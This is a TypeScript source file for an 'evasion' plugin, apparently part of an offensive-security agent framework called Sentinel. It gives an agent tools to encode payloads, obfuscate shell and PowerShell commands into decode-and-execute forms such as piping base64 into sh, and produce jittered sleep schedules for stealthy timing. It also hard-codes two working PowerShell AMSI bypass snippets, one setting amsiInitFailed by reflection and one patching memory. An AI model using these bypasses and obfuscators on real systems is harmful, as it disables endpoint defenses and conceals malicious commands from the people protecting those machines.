/**
 * Payload encoding and command-obfuscation helpers for Sentinel plugin calls.
 *
 * Pure, deterministic transforms. The Sentinel adapter records the exact
 * output as evidence and enforces approval and budget.
 *
 * Sandboxed because it needs no host privileges.
 */

type PluginLogger = {
  debug: (message: string, fields?: Record<string, unknown>) => void;
  info: (message: string, fields?: Record<string, unknown>) => void;
  warn: (message: string, fields?: Record<string, unknown>) => void;
  error: (message: string, fields?: Record<string, unknown>) => void;
};

type Context = {
  readonly pluginName: string;
  readonly log: PluginLogger;
  readonly config: Readonly<Record<string, unknown>>;
};

export const manifest = {
  name: "evasion",
  version: "0.1.0",
  description:
    "Payload encoding, command obfuscation, and simple AMSI snippets.",
  classification: "INTERNAL" as const,
  trust: "sandboxed" as const,
  declaredEndpoints: [],
};

const payload = {
  type: "string",
  description: "Input payload up to 16384 characters.",
  required: true,
};

export const toolDefinitions = [
  {
    name: "encode",
    description: "Encode a payload with base64, hex, URL, ROT13, or XOR.",
    parameters: {
      payload,
      encoding: {
        type: "string",
        description: "Encoding to apply.",
        enum: ["base64", "hex", "url", "rot13", "xor"],
        required: true,
      },
      key: {
        type: "string",
        description: "XOR key (default sentinel).",
      },
    },
  },
  {
    name: "obfuscate_command",
    description:
      "Rewrite a command into a concatenated, environment, or base64 form.",
    parameters: {
      command: {
        type: "string",
        description: "Command up to 8192 characters.",
        required: true,
      },
      style: {
        type: "string",
        description: "Obfuscation style.",
        enum: ["powershell_concat", "bash_concat", "env", "base64"],
        required: true,
      },
    },
  },
  {
    name: "amsi_bypass",
    description: "Return a bounded PowerShell AMSI bypass snippet.",
    parameters: {
      variant: {
        type: "string",
        description: "Snippet variant.",
        enum: ["reflection", "patch", "none"],
      },
    },
  },
  {
    name: "sleep_jitter",
    description: "Generate a bounded sleep schedule with per-iteration jitter.",
    parameters: {
      baseMs: {
        type: "integer",
        description: "Base sleep from 100 to 3600000 ms.",
      },
      jitterPercent: {
        type: "integer",
        description: "Jitter from 0 to 100 percent.",
      },
      iterations: {
        type: "integer",
        description: "Iterations from 1 to 100.",
      },
    },
  },
];

function boundedText(value: unknown, limit: number): value is string {
  return typeof value === "string" && value.length > 0 &&
    value.length <= limit &&
    !value.includes("\0");
}

function boundedInt(
  value: unknown,
  min: number,
  max: number,
  fallback: number,
) {
  return typeof value === "number" && Number.isSafeInteger(value) &&
      value >= min && value <= max
    ? value
    : fallback;
}

function bytesOf(value: string) {
  return new TextEncoder().encode(value);
}

function base64(value: string) {
  const bytes = bytesOf(value);
  let binary = "";
  for (let index = 0; index < bytes.length; index += 0x8000) {
    binary += String.fromCharCode(...bytes.subarray(index, index + 0x8000));
  }
  return btoa(binary);
}

function hex(value: string) {
  return [...bytesOf(value)].map((byte) => byte.toString(16).padStart(2, "0"))
    .join("");
}

function rot13(value: string) {
  return value.replace(/[a-z]/gi, (character) => {
    const base = character <= "Z" ? 65 : 97;
    return String.fromCharCode(
      (character.charCodeAt(0) - base + 13) % 26 + base,
    );
  });
}

function xor(value: string, key: string) {
  const data = bytesOf(value);
  const secret = bytesOf(key);
  return [...data].map((byte, index) =>
    (byte ^ secret[index % secret.length]).toString(16).padStart(2, "0")
  ).join("");
}

function encode(input: Record<string, unknown>) {
  const value = input.payload;
  const type = input.encoding;
  if (!boundedText(value, 16_384) || typeof type !== "string") {
    return "Error: Supply a bounded payload and encoding.";
  }
  const key = boundedText(input.key, 256) ? input.key : "sentinel";
  const result = type === "base64"
    ? base64(value)
    : type === "hex"
    ? hex(value)
    : type === "url"
    ? encodeURIComponent(value)
    : type === "rot13"
    ? rot13(value)
    : type === "xor"
    ? xor(value, key)
    : undefined;
  return result === undefined
    ? "Error: Unknown encoding."
    : JSON.stringify({ encoding: type, result, bytes: bytesOf(value).length });
}

function concat(value: string, quote: string) {
  const chunks = value.match(/.{1,8}/gs) ?? [value];
  return chunks.map((chunk) => `${quote}${chunk}${quote}`).join("+");
}

function obfuscate(input: Record<string, unknown>) {
  const value = input.command;
  const style = input.style;
  if (!boundedText(value, 8192) || typeof style !== "string") {
    return "Error: Supply a bounded command and style.";
  }
  const result = style === "powershell_concat"
    ? concat(value, "'")
    : style === "bash_concat"
    ? concat(value, '"')
    : style === "env"
    ? `SENTINEL_CMD=${JSON.stringify(value)}; eval "$SENTINEL_CMD"`
    : style === "base64"
    ? `echo ${base64(value)} | base64 -d | sh`
    : undefined;
  return result === undefined
    ? "Error: Unknown obfuscation style."
    : JSON.stringify({ style, result });
}

function amsi(variant: unknown) {
  if (variant === "none") return JSON.stringify({ variant, snippet: "" });
  if (variant === "patch") {
    return JSON.stringify({
      variant: "patch",
      snippet:
        "$a=[Ref].Assembly.GetTypes();$b=$a|?{$_.Name -like '*iUtils'};$c=$b.GetFields('NonPublic,Static');$d=$c|?{$_.Name -like '*Context'};$e=$d.GetValue($null);[IntPtr]$f=$e.GetType().GetFields('NonPublic,Instance')[0].GetValue($e);[Runtime.InteropServices.Marshal]::WriteByte([IntPtr]$f, 0, 0xEB)",
    });
  }
  return JSON.stringify({
    variant: "reflection",
    snippet:
      "[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)",
  });
}

function jitter(input: Record<string, unknown>) {
  const base = boundedInt(input.baseMs, 100, 3_600_000, 30_000);
  const percent = boundedInt(input.jitterPercent, 0, 100, 20);
  const iterations = boundedInt(input.iterations, 1, 100, 10);
  const delays = Array.from({ length: iterations }, (_, index) => {
    const spread = Math.floor(base * (percent / 100));
    const offset = spread
      ? Math.floor((index * 2654435761) % (spread * 2 + 1)) - spread
      : 0;
    return Math.max(0, base + offset);
  });
  return JSON.stringify({ baseMs: base, jitterPercent: percent, delays });
}

export function createExecutor(context: Context) {
  return async (
    name: string,
    input: Record<string, unknown>,
  ): Promise<string | null> => {
    switch (name) {
      case "encode":
        context.log.debug("Encoding payload", { encoding: input.encoding });
        return encode(input);
      case "obfuscate_command":
        context.log.debug("Obfuscating command", { style: input.style });
        return obfuscate(input);
      case "amsi_bypass":
        return amsi(input.variant);
      case "sleep_jitter":
        return jitter(input);
      default:
        return null;
    }
  };
}
